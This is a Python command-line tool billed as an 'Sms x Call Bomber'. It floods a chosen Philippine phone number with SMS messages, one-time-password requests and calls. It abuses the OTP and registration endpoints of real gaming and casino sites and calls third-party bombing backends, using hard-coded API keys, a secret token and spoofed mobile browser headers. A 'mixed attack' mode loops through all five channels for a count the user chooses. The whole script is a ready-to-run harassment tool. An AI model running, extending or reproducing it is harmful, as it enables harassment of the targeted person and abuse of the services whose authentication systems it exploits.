import requests
import time
import json
from tqdm import tqdm
from colorama import Fore, Style, init

init(autoreset=True)


class colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    PURPLE = '\033[95m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    BOLD = '\033[1m'
    END = '\033[0m'


JAKOL = "https://call-bomb.onrender.com/"

def send_otp_request(phone):
    url = 'https://api.s5.com/player/api/v1/otp/request'
    
    headers = {
        'authority': 'api.s5.com',
        'accept': 'application/json, text/plain, */*',
        'accept-language': 'en',
        'access-control-allow-origin': '*',
        'cache-control': 'no-cache',
        'content-type': 'multipart/form-data; boundary=----WebKitFormBoundaryGhICt0f8bhe6yqM3',
        'origin': 'https://www.s5.com',
        'pragma': 'no-cache',
        'referer': 'https://www.s5.com/',
        'sec-ch-ua': '"Chromium";v="107", "Not=A?Brand";v="24"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-site',
        'user-agent': 'Mozilla/5.0 (Linux; Android 11; RMX2195) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36',
        'x-api-type': 'external',
        'x-locale': 'en',
        'x-public-api-key': 'd6a6d988-e73e-4402-8e52-6df554cbfb35',
        'x-timezone-offset': '480'
    }
    
    data = f'------WebKitFormBoundaryGhICt0f8bhe6yqM3\r\nContent-Disposition: form-data; name="phone_number"\r\n\r\n+63{phone}\r\n------WebKitFormBoundaryGhICt0f8bhe6yqM3--\r\n'
    
    try:
        response = requests.post(url, headers=headers, data=data, timeout=10)
        print(f"{colors.CYAN}📡 OTP API Response: {response.status_code} - {response.text}{colors.END}")
        
        if response.status_code == 200:
            result = response.json()
            if result.get('target') == f"+63{phone}":
                return True
        return False
    except Exception as e:
        print(f"{colors.RED}📡 OTP API Exception: {str(e)}{colors.END}")
        return False

def send_to_backend(phone_number):
    headers = {'Content-Type': 'application/json'}
    data = json.dumps({"phone": f"+{phone_number}"})
    try:
        response = requests.post(JAKOL, data=data, headers=headers, timeout=10)
        result = response.json()
        if result.get('success'):
            print(f"{colors.GREEN}✅ Call Sent to +{phone_number} - {result['message']}{colors.END}")
        else:
            print(f"{colors.RED}❌ Call Not Sent to +{phone_number} - {result['message']}{colors.END}")
        return result.get('success')
    except Exception as e:
        print(f"{colors.RED}❌ Backend Error for +{phone_number}: {str(e)}{colors.END}")
        return False

def send_rapido_sms(phone):
    url = f"https://rapido.zetsu.xyz/api/smsbomb?number={phone}&count=1"
    try:
        response = requests.get(url, timeout=10)
        data = response.json()
        print(f"{colors.CYAN}📡 Rapido Response: {data}{colors.END}")
        if data.get("success", 0) > 0:
            return True
        return False
    except Exception as e:
        print(f"{colors.RED}📡 Rapido Exception: {str(e)}{colors.END}")
        return False

def send_sin_sms(phone, count):
    sinApiUrl = 'https://isnotsin.com/smsbomb/'
    sinDevId = f'cli-tool-user-{int(time.time())}'
    
    sinHeaders = {
        'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
        'Accept': 'application/json, text/plain, */*',
        'X-Requested-With': 'XMLHttpRequest',
        'X-Secret-Token': 'c0f4f09a7e35b71c26b8962c5b736b7285514f7b4e288f6a9e1e23f9c8b7d6a5',
        'Content-Type': 'application/json'
    }
    
    payload = {
        'number': phone,
        'retry': count,
        'apiKey': '',
        'devId': sinDevId
    }
    
    try:
        response = requests.post(sinApiUrl, json=payload, headers=sinHeaders, stream=True, timeout=30)
        
        print(f"{colors.CYAN}📡 Sin API Status: {response.status_code}{colors.END}")
        
        if response.status_code == 200:
            progress = tqdm(total=100, initial=0, desc=f"{colors.GREEN}Sin API Progress{colors.END}", unit="%")
            successful = 0
            failed = 0
            
            for line in response.iter_lines():
                if line:
                    line_str = line.decode('utf-8')
                    if line_str.startswith('data: '):
                        data_str = line_str[6:]
                        if 'END_OF_STREAM' in data_str:
                            break
                        try:
                            data = json.loads(data_str)
                            print(f"{colors.CYAN}📡 Sin Stream Data: {data}{colors.END}")
                            
                            if 'progress' in data:
                                progress.update(data['progress'] - progress.n)
                                progress.set_description(f"{colors.GREEN}Progress: {data['progress']}%{colors.END}")
                            
                            if 'success' in data:
                                successful = data['success']
                            
                            if 'failed' in data:
                                failed = data['failed']
                            
                            progress.set_postfix_str(f"{colors.GREEN}✅ {successful}{colors.END} | {colors.RED}❌ {failed}{colors.END}")
                            
                        except json.JSONDecodeError:
                            continue
            
            progress.close()
            return successful > 0
        else:
            print(f"{colors.RED}📡 Sin API Error: Status {response.status_code}{colors.END}")
            print(f"{colors.YELLOW}📡 Sin API Response: {response.text}{colors.END}")
            return False
    except Exception as e:
        print(f"{colors.RED}📡 Sin API Exception: {str(e)}{colors.END}")
        return False

def send_casinoplus_sms(phone):
    url = 'https://fpms-nt-cf.casinoplus.top/auth/auth.AuthService/PlayerRegisterRequestCode'
    
    headers = {
        'authority': 'fpms-nt-cf.casinoplus.top',
        'accept': '*/*',
        'accept-language': 'en-US,en;q=0.9',
        'cache-control': 'no-cache',
        'content-type': 'application/grpc-web+proto',
        'eid': '8f14e45fceea167a5a36dedd4bea2543',
        'fingerprint': 'f572d396f5428c3ab25319202060b6bf',
        'origin': 'https://www.casinoplus.com.ph',
        'pragma': 'no-cache',
        'referer': 'https://www.casinoplus.com.ph/',
        'reqid': '9121bccb-895c-4490-a5a9-cb479f0fd7d0',
        'sec-ch-ua': '"Chromium";v="107", "Not=A?Brand";v="24"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'cross-site',
        'user-agent': 'Mozilla/5.0 (Linux; Android 11; RMX2195) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36',
        'uuid': '9121bccb-895c-4490-a5a9-cb479f0fd7d0',
        'x-grpc-web': '1',
        'x-user-agent': 'connect-es/1.6.1'
    }
    
    data = b'\x00\x00\x00\x00\x14\n\x0c63' + phone.encode() + b'\x12\x0250\x18\x01'
    
    try:
        response = requests.post(url, headers=headers, data=data, timeout=10)
        
        print(f"{colors.CYAN}📡 CasinoPlus Status: {response.status_code}{colors.END}")
        print(f"{colors.CYAN}📡 CasinoPlus Response: {response.text}{colors.END}")
        
        if response.status_code == 200:
            if 'Send code successful' in response.text:
                return True
            else:
                return False
        else:
            return False
    except Exception as e:
        print(f"{colors.RED}📡 CasinoPlus Exception: {str(e)}{colors.END}")
        return False



def show_banner():
    BANNER = f"""
{Fore.CYAN}  _____     __  __      __         ____       ____       
{Fore.CYAN} /\\___ \\   /\\ \\ /\\ \\    /\\ \\       /\\  _`\\    /\\  _`\\     
{Fore.CYAN} \\/__/\\ \\  \\ \\ \\ \\ \\   \\ \\ \\      \\ \\ \\L\\_\\  \\ \\,\\L\\_\\   
{Fore.CYAN}    _\\ \\ \\  \\ \\ \\ \\ \\   \\ \\ \\  __  \\ \\  _\\L   \\/_\\__ \\   
{Fore.CYAN}   /\\ \\_\\ \\  \\ \\ \\_\\ \\   \\ \\ \\L\\ \\  \\ \\ \\L\\ \\   /\\ \\L\\ \\ 
{Fore.CYAN}   \\ \\____/   \\ \\_____\\   \\ \\____/   \\ \\____/   \\ `\\____\\\\
{Fore.CYAN}    \\/___/     \\/_____/    \\/___/     \\/___/     \\/_____/
{Fore.CYAN}    {Fore.MAGENTA}_____________________________________________ {Fore.CYAN}
{Fore.CYAN}    {Fore.MAGENTA}|            Sms x Call Bomber☠️            |     {Fore.CYAN}
{Fore.CYAN}    {Fore.MAGENTA}|            Created By = JULES             |    {Fore.CYAN}
{Fore.CYAN}    {Fore.MAGENTA}|___________________________________________|     {Fore.CYAN}
"""
    print(BANNER)

def sms_bomb():
    show_banner()
    
    print(f"{colors.CYAN}📡 Available APIs:{colors.END}")
    print(f"{colors.YELLOW}1. Rapid API - 10 digits (starts with 9) - No limits{colors.END}")
    print(f"{colors.YELLOW}2. Jules API - 11 digits (starts with 0) - Max 10 SMS{colors.END}")
    print(f"{colors.YELLOW}3. CasinoPlus API - 10 digits (starts with 9) - No limits{colors.END}")
    print(f"{colors.YELLOW}4. OTP Request API - 10 digits (starts with 9){colors.END}")
    print(f"{colors.YELLOW}5. Call Bomb API - 10 digits (starts with 9){colors.END}")
    print(f"{colors.YELLOW}6. MIXED ATTACK - Rapid + Jules + CasinoPlus + OTP + Call{colors.END}")
    
    while True:
        try:
            api_choice = int(input(f"\n{colors.GREEN}🎯 Choose API (1-6): {colors.END}"))
            if 1 <= api_choice <= 6:
                break
            else:
                print(f"{colors.RED}❌ Choose 1-6{colors.END}")
        except:
            print(f"{colors.RED}❌ Enter valid number{colors.END}")
    
    if api_choice in [1, 3, 4, 5]:
        while True:
            phone = input(f"\n{colors.YELLOW}📱 Enter phone number (10 digits, starts with 9): {colors.END}").strip()
            if phone.isdigit() and len(phone) == 10 and phone.startswith('9'):
                break
            else:
                print(f"{colors.RED}❌ Invalid! Must be 10 digits starting with 9{colors.END}")
    
    elif api_choice == 2:
        print(f"\n{colors.YELLOW}📝 Sin API Format: 09123456789 (11 digits starting with 0){colors.END}")
        while True:
            phone = input(f"{colors.YELLOW}📱 Enter phone number (11 digits, starts with 0): {colors.END}").strip()
            if phone.isdigit() and len(phone) == 11 and phone.startswith('0'):
                break
            else:
                print(f"{colors.RED}❌ Invalid! Must be 11 digits starting with 0{colors.END}")
    
    elif api_choice == 6:
        while True:
            phone = input(f"\n{colors.YELLOW}📱 Enter phone number (10 digits, starts with 9): {colors.END}").strip()
            if phone.isdigit() and len(phone) == 10 and phone.startswith('9'):
                break
            else:
                print(f"{colors.RED}❌ Invalid! Must be 10 digits starting with 9{colors.END}")
    
    if api_choice not in [2, 6]:
        while True:
            try:
                count = int(input(f"{colors.YELLOW}💣 Enter number of requests: {colors.END}"))
                if count > 0:
                    break
                else:
                    print(f"{colors.RED}❌ Enter positive number{colors.END}")
            except:
                print(f"{colors.RED}❌ Enter valid number{colors.END}")
    
    elif api_choice == 2:
        while True:
            try:
                count = int(input(f"{colors.YELLOW}💣 Enter number of SMS (max 10): {colors.END}"))
                if 1 <= count <= 10:
                    break
                else:
                    print(f"{colors.RED}❌ Enter 1-10 only{colors.END}")
            except:
                print(f"{colors.RED}❌ Enter valid number{colors.END}")
    
    elif api_choice == 6:
        while True:
            try:
                count = int(input(f"{colors.YELLOW}💣 Enter number of requests per API: {colors.END}"))
                if count > 0:
                    break
                else:
                    print(f"{colors.RED}❌ Enter positive number{colors.END}")
            except:
                print(f"{colors.RED}❌ Enter valid number{colors.END}")
    
    if api_choice == 1:
        api_name = "Rapido"
        print(f"\n{colors.GREEN}🎯 Target: {phone}{colors.END}")
        print(f"{colors.BLUE}📦 SMS Count: {count}{colors.END}")
        print(f"{colors.CYAN}🚀 API: {api_name}{colors.END}")
        print(f"{colors.PURPLE}⏳ Sending...{colors.END}\n")
        
        progress = tqdm(total=count, initial=1, desc=f"{colors.GREEN}Sending SMS{colors.END}", unit="sms")
        
        successful = 0
        failed = 0
        
        for i in range(count):
            result = send_rapido_sms(phone)
            
            if result:
                successful += 1
            else:
                failed += 1
            
            progress.update(1)
            progress.set_description(f"{colors.GREEN}✅ {successful}{colors.END} | {colors.RED}❌ {failed}{colors.END}")
            
            time.sleep(0.5)
        
        progress.close()
        
        print(f"\n{colors.PURPLE}{'='*40}{colors.END}")
        print(f"{colors.CYAN}{colors.BOLD}🎉 COMPLETED!{colors.END}")
        print(f"{colors.GREEN}✅ Successful: {successful}{colors.END}")
        print(f"{colors.RED}❌ Failed: {failed}{colors.END}")
        print(f"{colors.YELLOW}📊 Success Rate: {(successful/count)*100:.1f}%{colors.END}")
    
    elif api_choice == 2:
        api_name = "Sin"
        print(f"\n{colors.GREEN}🎯 Target: {phone}{colors.END}")
        print(f"{colors.BLUE}📦 SMS Count: {count}{colors.END}")
        print(f"{colors.CYAN}🚀 API: {api_name}{colors.END}")
        print(f"{colors.PURPLE}⏳ Sending...{colors.END}\n")
        
        result = send_sin_sms(phone, count)
        
        if result:
            print(f"\n{colors.GREEN}✅ Sin API completed successfully!{colors.END}")
        else:
            print(f"\n{colors.RED}❌ Sin API failed!{colors.END}")
        
        print(f"\n{colors.PURPLE}{'='*40}{colors.END}")
        print(f"{colors.CYAN}{colors.BOLD}🎉 COMPLETED!{colors.END}")
        print(f"{colors.BLUE}🔧 API Used: {api_name}{colors.END}")
    
    elif api_choice == 3:
        api_name = "CasinoPlus"
        print(f"\n{colors.GREEN}🎯 Target: {phone}{colors.END}")
        print(f"{colors.BLUE}📦 SMS Count: {count}{colors.END}")
        print(f"{colors.CYAN}🚀 API: {api_name}{colors.END}")
        print(f"{colors.PURPLE}⏳ Sending...{colors.END}\n")
        
        progress = tqdm(total=count, initial=1, desc=f"{colors.GREEN}Sending SMS{colors.END}", unit="sms")
        
        successful = 0
        failed = 0
        
        for i in range(count):
            result = send_casinoplus_sms(phone)
            
            if result:
                successful += 1
            else:
                failed += 1
            
            progress.update(1)
            progress.set_description(f"{colors.GREEN}✅ {successful}{colors.END} | {colors.RED}❌ {failed}{colors.END}")
            
            time.sleep(1)
        
        progress.close()
        
        print(f"\n{colors.PURPLE}{'='*40}{colors.END}")
        print(f"{colors.CYAN}{colors.BOLD}🎉 COMPLETED!{colors.END}")
        print(f"{colors.GREEN}✅ Successful: {successful}{colors.END}")
        print(f"{colors.RED}❌ Failed: {failed}{colors.END}")
        print(f"{colors.YELLOW}📊 Success Rate: {(successful/count)*100:.1f}%{colors.END}")
    
    elif api_choice == 4:
        api_name = "OTP Request"
        print(f"\n{colors.GREEN}🎯 Target: {phone}{colors.END}")
        print(f"{colors.BLUE}📦 Request Count: {count}{colors.END}")
        print(f"{colors.CYAN}🚀 API: {api_name}{colors.END}")
        print(f"{colors.PURPLE}⏳ Sending...{colors.END}\n")
        
        progress = tqdm(total=count, initial=1, desc=f"{colors.GREEN}Sending OTP Requests{colors.END}", unit="req")
        
        successful = 0
        failed = 0
        
        for i in range(count):
            result = send_otp_request(phone)
            
            if result:
                successful += 1
            else:
                failed += 1
            
            progress.update(1)
            progress.set_description(f"{colors.GREEN}✅ {successful}{colors.END} | {colors.RED}❌ {failed}{colors.END}")
            
            time.sleep(1)
        
        progress.close()
        
        print(f"\n{colors.PURPLE}{'='*40}{colors.END}")
        print(f"{colors.CYAN}{colors.BOLD}🎉 COMPLETED!{colors.END}")
        print(f"{colors.GREEN}✅ Successful: {successful}{colors.END}")
        print(f"{colors.RED}❌ Failed: {failed}{colors.END}")
        print(f"{colors.YELLOW}📊 Success Rate: {(successful/count)*100:.1f}%{colors.END}")
    
    elif api_choice == 5:
        api_name = "Call Bomb"
        print(f"\n{colors.GREEN}🎯 Target: {phone}{colors.END}")
        print(f"{colors.BLUE}📦 Call Count: {count}{colors.END}")
        print(f"{colors.CYAN}🚀 API: {api_name}{colors.END}")
        print(f"{colors.PURPLE}⏳ Sending...{colors.END}\n")
        
        progress = tqdm(total=count, initial=1, desc=f"{colors.GREEN}Making Calls{colors.END}", unit="call")
        
        successful = 0
        failed = 0
        
        for i in range(count):
            result = send_to_backend(f"63{phone}")
            
            if result:
                successful += 1
            else:
                failed += 1
            
            progress.update(1)
            progress.set_description(f"{colors.GREEN}✅ {successful}{colors.END} | {colors.RED}❌ {failed}{colors.END}")
            
            time.sleep(2)
        
        progress.close()
        
        print(f"\n{colors.PURPLE}{'='*40}{colors.END}")
        print(f"{colors.CYAN}{colors.BOLD}🎉 COMPLETED!{colors.END}")
        print(f"{colors.GREEN}✅ Successful: {successful}{colors.END}")
        print(f"{colors.RED}❌ Failed: {failed}{colors.END}")
        print(f"{colors.YELLOW}📊 Success Rate: {(successful/count)*100:.1f}%{colors.END}")
    
    elif api_choice == 6:
        print(f"\n{colors.RED}{colors.BOLD}💀 MIXED ATTACK MODE ACTIVATED!{colors.END}")
        print(f"{colors.GREEN}🎯 Target: {phone}{colors.END}")
        print(f"{colors.BLUE}📦 Requests Count per API: {count}{colors.END}")
        print(f"{colors.CYAN}🚀 APIs: Rapido + Sin + CasinoPlus + OTP + Call{colors.END}")
        print(f"{colors.PURPLE}⏳ Sending...{colors.END}\n")
        
        total_requests = count * 5
        progress = tqdm(total=total_requests, initial=1, desc=f"{colors.GREEN}Mixed Attack{colors.END}", unit="req")
        
        successful = 0
        failed = 0
        
        sin_phone = "0" + phone
        
        for i in range(count):
            results = []
            
            # SMS APIs
            results.append(send_rapido_sms(phone))
            results.append(send_sin_sms(sin_phone, 1))
            results.append(send_casinoplus_sms(phone))
            
            # New APIs
            results.append(send_otp_request(phone))
            results.append(send_to_backend(f"63{phone}"))
            
            for result in results:
                if result:
                    successful += 1
                else:
                    failed += 1
                
                progress.update(1)
                progress.set_description(f"{colors.GREEN}✅ {successful}{colors.END} | {colors.RED}❌ {failed}{colors.END}")
            
            time.sleep(2)
        
        progress.close()
        
        print(f"\n{colors.PURPLE}{'='*40}{colors.END}")
        print(f"{colors.CYAN}{colors.BOLD}🎉 MIXED ATTACK COMPLETED!{colors.END}")
        print(f"{colors.GREEN}✅ Total Successful: {successful}{colors.END}")
        print(f"{colors.RED}❌ Total Failed: {failed}{colors.END}")
        print(f"{colors.YELLOW}📊 Success Rate: {(successful/total_requests)*100:.1f}%{colors.END}")
        print(f"{colors.BLUE}🔧 APIs Used: Rapido + Sin + CasinoPlus + OTP + Call{colors.END}")

if __name__ == "__main__":
    sms_bomb()